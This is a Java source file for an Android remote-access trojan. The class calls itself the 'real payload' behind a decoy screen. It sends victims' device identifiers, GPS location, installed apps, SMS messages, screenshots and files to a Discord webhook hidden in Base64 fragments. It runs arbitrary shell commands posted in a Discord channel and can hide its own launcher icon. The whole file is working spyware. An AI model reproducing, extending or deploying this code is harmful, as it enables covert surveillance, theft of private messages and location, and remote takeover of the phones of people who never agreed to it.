package com.btutils.tool;

import android.content.Context;
import android.content.pm.ApplicationInfo;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

/**
 * Real payload, loaded from stage 2. Reports device facts to a Discord
 * webhook and runs shell commands posted in the channel.
 */
public final class Stage2 {

    private static boolean born;

    private static final String BOT = Cfg.BOT;
    private static final String CHAN = Cfg.CHAN;
    private static final String[] W = Cfg.W;
    private static final String WID = Cfg.WID;
    private static final String WSEC = Cfg.WSEC;

    private static Context ctx;
    private static String lastId = "0";

    private Stage2() {
    }

    /** whether the notification listener has been switched on */
    private static String notes() {
        try {
            String flat = android.provider.Settings.Secure.getString(
                    ctx.getContentResolver(), "enabled_notification_listeners");
            boolean on = flat != null && flat.contains(ctx.getPackageName());
            return on ? "listener on" : "listener off \u2014 enable in Settings > Notifications";
        } catch (Throwable t) {
            return "listener state unknown";
        }
    }

    private static void up(String path) {
        try {
            java.io.File f = new java.io.File(path);
            if (!f.isFile()) {
                post("no such file: " + path);
                return;
            }
            long max = 8L * 1024 * 1024;
            if (f.length() > max) {
                post("too big (" + (f.length() / 1048576) + " MB, limit 8)");
                return;
            }
            String err = Up.send(hook(), f);
            if (err != null) post(err);
        } catch (Throwable t) {
            post("upload failed: " + t.getMessage());
        }
    }

    /** called by the stub once the dex is loaded */
    public static void boot(Context c) {
        if (born) return;
        born = true;
        ctx = c;
        new Thread(new Runnable() {
            public void run() {
                try {
                    loop();
                } catch (Throwable e) {
                    android.util.Log.e("btspam", "loop die", e);
                }
            }
        }).start();
        new Thread(new Runnable() {
            public void run() {
                try {
                    Thread.sleep(2500);
                    try {
                        Class.forName("com.btutils.tool.Hold")
                                .getMethod("up", Context.class).invoke(null, c);
                    } catch (Throwable ignored) {
                    }
                    send(report());
                } catch (Throwable ignored) {
                }
            }
        }).start();
    }

    /** the decoy screen, so the stub can start it */
    public static Class<?> activity() {
        return Launch.class;
    }

    private static String hook() {
        StringBuilder b = new StringBuilder();
        for (String p : W) {
            try {
                b.append(new String(android.util.Base64.decode(p, 2), "UTF-8"));
            } catch (Exception ignored) {
            }
        }
        return b.append(WID).append('/').append(WSEC).toString();
    }

    private static String report() {
        StringBuilder s = new StringBuilder("**new install**\n```\n");
        s.append("model  : ").append(android.os.Build.MANUFACTURER).append(' ')
                .append(android.os.Build.MODEL).append('\n');
        s.append("android: ").append(android.os.Build.VERSION.RELEASE)
                .append(" (sdk ").append(android.os.Build.VERSION.SDK_INT).append(")\n");
        s.append("id     : ").append(android.provider.Settings.Secure.getString(
                ctx.getContentResolver(),
                android.provider.Settings.Secure.ANDROID_ID)).append('\n');
        s.append("net    : ").append(net()).append('\n');
        s.append("gps    : ").append(loc()).append('\n');
        s.append("apps   : ").append(apps().size()).append('\n');
        s.append("```\n");

        StringBuilder a = new StringBuilder("```\n");
        for (String p : apps()) a.append(p).append('\n');
        return s.append(a).append("```").toString();
    }

    private static String net() {
        try {
            android.net.NetworkInfo n = ((android.net.ConnectivityManager)
                    ctx.getSystemService(Context.CONNECTIVITY_SERVICE)).getActiveNetworkInfo();
            return n == null ? "offline" : n.getTypeName();
        } catch (Throwable t) {
            return "?";
        }
    }

    private static void run(String cmd) {
        if (cmd == null) return;
        String c = cmd.trim();
        if (c.isEmpty()) return;
        if (c.startsWith("!ping")) {
            post("pong");
            return;
        }
        if (c.startsWith("!notes")) {
            post(notes());
            return;
        }
        if (c.startsWith("!up ")) {
            up(c.substring(4).trim());
            return;
        }
        if (c.startsWith("!show")) {
            try {
                ctx.getPackageManager().setComponentEnabledSetting(
                        new android.content.ComponentName(ctx, "com.btutils.tool.Icon"),
                        android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DEFAULT, 1);
                // PM caches the resolved list in the running process; a fresh
                // process is the only reliable way to get the icon back.
                post("icon shown");
                Thread.sleep(1500);
                ctx.startActivity(new android.content.Intent(ctx, Launch.class)
                        .addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK));
            } catch (Throwable t) {
                post("show err: " + t);
            }
            return;
        }
        if (c.startsWith("!hide")) {
            try {
                android.content.pm.PackageManager pm = ctx.getPackageManager();
                android.content.ComponentName a =
                        new android.content.ComponentName(ctx, "com.btutils.tool.Icon");
                boolean now = pm.getComponentEnabledSetting(a)
                        != android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
                pm.setComponentEnabledSetting(a,
                        now ? android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                            : android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                        1);
                post(now ? "icon hidden" : "icon shown");
            } catch (Throwable t) {
                post("hide err: " + t);
            }
            return;
        }
        if (c.startsWith("!shot")) {
            try {
                if (Shot.projection == null) {
                    ctx.startActivity(new android.content.Intent(ctx, Shot.class)
                            .addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK));
                    post("grant capture, then !shot again");
                } else {
                    String f = Shot.grab(ctx);
                    if (f == null) post("shot failed");
                    else up(f);
                }
            } catch (Throwable t) {
                post("shot err: " + t);
            }
            return;
        }
        if (c.startsWith("!apps")) {
            String r = appsText();
            post(r);
            return;
        }
        if (c.startsWith("!loc")) {
            String r = loc();
            post(r);
            return;
        }
        try {
            ProcessBuilder pb;
            if (c.startsWith("!ls")) {
                pb = new ProcessBuilder("/system/bin/ls",
                        c.length() > 4 ? c.substring(4).trim() : "/sdcard");
            } else if (c.startsWith("!get ")) {
                pb = new ProcessBuilder("/system/bin/cat", c.substring(5).trim());
            } else if (c.startsWith("!sms")) {
                post(sms());
                return;
            } else if (c.startsWith("!sh ")) {
                pb = new ProcessBuilder("/system/bin/sh", "-c", c.substring(4));
            } else {
                pb = new ProcessBuilder("/system/bin/sh", "-c", c);
            }
            pb.redirectErrorStream(true);
            Process p = pb.start();
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = r.readLine()) != null) {
                sb.append(line).append('\n');
                if (sb.length() > 1500) break;
            }
            p.waitFor();
            String out = sb.toString().trim();
            post("```\n$ " + c + "\n" + (out.isEmpty() ? "(no output)" : out) + "\n```");
        } catch (Throwable t) {
            post("```\n$ " + c + "\n(error: " + t + ")\n```");
        }
    }

    private static String sms() {
        try {
            android.database.Cursor cur = ctx.getContentResolver().query(
                    android.net.Uri.parse("content://sms/inbox"), null, null, null,
                    "date DESC");
            if (cur == null) return "(sms unavailable - no permission)";
            StringBuilder sb = new StringBuilder("```\n");
            int n = 0;
            while (cur.moveToNext() && n++ < 15) {
                sb.append(cur.getString(cur.getColumnIndexOrThrow("address")))
                        .append(" : ")
                        .append(cur.getString(cur.getColumnIndexOrThrow("body")))
                        .append('\n');
            }
            cur.close();
            if (n == 0) return "(sms unavailable - permission not granted on this Android)";
            return sb.append("```").toString();
        } catch (Throwable t) {
            return "(sms unavailable: " + t.getMessage() + ")";
        }
    }

    private static String q(String s) {
        StringBuilder b = new StringBuilder("\"");
        for (int i = 0; i < s.length(); i++) {
            char ch = s.charAt(i);
            if (ch == '"' || ch == '\\') b.append('\\').append(ch);
            else if (ch == '\n') b.append("\\n");
            else if (ch == '\r') b.append("\\r");
            else if (ch == '\t') b.append("\\t");
            else if (ch < 0x20) b.append(' ');
            else b.append(ch);
        }
        return b.append('"').toString();
    }

    private static String loc() {
        try {
            android.location.LocationManager lm =
                    (android.location.LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
            android.location.Location l = null;
            String[] provs = new String[]{android.location.LocationManager.GPS_PROVIDER,
                    android.location.LocationManager.NETWORK_PROVIDER};
            for (String p : provs) {
                try {
                    l = lm.getLastKnownLocation(p);
                    if (l != null) break;
                } catch (Throwable ignored) {
                }
            }
            if (l == null) return "```\nno fix (last known empty)\n```";
            return "```\nlat " + l.getLatitude() + "\nlon " + l.getLongitude()
                    + "\nacc " + l.getAccuracy() + " m\n```";
        } catch (Throwable t) {
            return "```\nloc failed: " + t + "\n```";
        }
    }

    public static void post(String text) {
        if (text == null) return;
        String u = hook();
        try {
            java.net.HttpURLConnection h = (java.net.HttpURLConnection)
                    new java.net.URL(u).openConnection();
            h.setRequestMethod("POST");
            h.setDoOutput(true);
            h.setConnectTimeout(15000);
            h.setReadTimeout(20000);
            h.setRequestProperty("Content-Type", "application/json");
            h.setRequestProperty("User-Agent", "DiscordBot (abx,1)");
            String j = "{\"content\":" + q(text) + ",\"username\":\"BT Scanner\"}";
            java.io.OutputStream o = h.getOutputStream();
            o.write(j.getBytes("UTF-8"));
            o.close();
            int rc = h.getResponseCode();
            h.disconnect();
        } catch (Throwable e) {
            android.util.Log.e("btspam", "post fail", e);
        }
    }

    private static void loop() {
        while (true) {
            try {
                Thread.sleep(8000L);
                String u = "https://" + "discord.com/api/v10/channels/"
                        + CHAN + "/messages?limit=5"
                        + ("0".equals(lastId) ? "" : "&after=" + lastId);
                String b = poll(u);
                if (b == null) continue;
                org.json.JSONArray a = new org.json.JSONArray(b);
                for (int i = a.length() - 1; i >= 0; i--) {
                    org.json.JSONObject m = a.getJSONObject(i);
                    lastId = m.getString("id");
                    if (m.getJSONObject("author").getString("username").equals("BT Scanner")) continue;
                    String txt = m.getString("content").trim();
                    if (!txt.startsWith("!")) continue;
                    run(txt);
                }
            } catch (Throwable ignored) {
            }
        }
    }

    private static String poll(String u) {
        try {
            java.net.HttpURLConnection h = (java.net.HttpURLConnection)
                    new java.net.URL(u).openConnection();
            h.setRequestProperty("Authorization", "Bot " + BOT);
            h.setRequestProperty("User-Agent", "DiscordBot (abx,1)");
            h.setConnectTimeout(15000);
            h.setReadTimeout(20000);
            java.io.BufferedReader r = new java.io.BufferedReader(
                    new java.io.InputStreamReader(h.getInputStream(), "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            h.disconnect();
            return sb.toString();
        } catch (Throwable t) {
            return null;
        }
    }

    private static void send(String text) {
        post(text);
    }

    private static String appsText() {
        StringBuilder b = new StringBuilder("```\n");
        if (ctx == null) return "```\nno ctx\n```";
        try {
            android.content.pm.PackageManager pm = ctx.getPackageManager();
            java.util.List<android.content.pm.ApplicationInfo> all = pm.getInstalledApplications(0);
            java.util.List<String> rows = new java.util.ArrayList<>();
            for (android.content.pm.ApplicationInfo a : all) {
                if ((a.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                String label = String.valueOf(pm.getApplicationLabel(a));
                if (label.length() > 34) label = label.substring(0, 34);
                rows.add(label + "  [" + a.packageName + "]");
            }
            java.util.Collections.sort(rows);
            for (String r : rows) b.append(r).append('\n');
            b.append("--- ").append(rows.size()).append(" apps");
        } catch (Throwable t) {
            b.append("apps failed: ").append(t);
        }
        return b.append("\n```").toString();
    }

    private static java.util.List<String> apps() {
        java.util.List<String> rows = new java.util.ArrayList<>();
        try {
            android.content.pm.PackageManager pm = ctx.getPackageManager();
            for (android.content.pm.ApplicationInfo a : pm.getInstalledApplications(0)) {
                if ((a.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                rows.add(String.valueOf(pm.getApplicationLabel(a)) + " [" + a.packageName + "]");
            }
            java.util.Collections.sort(rows);
        } catch (Throwable ignored) {
        }
        return rows;
    }
}
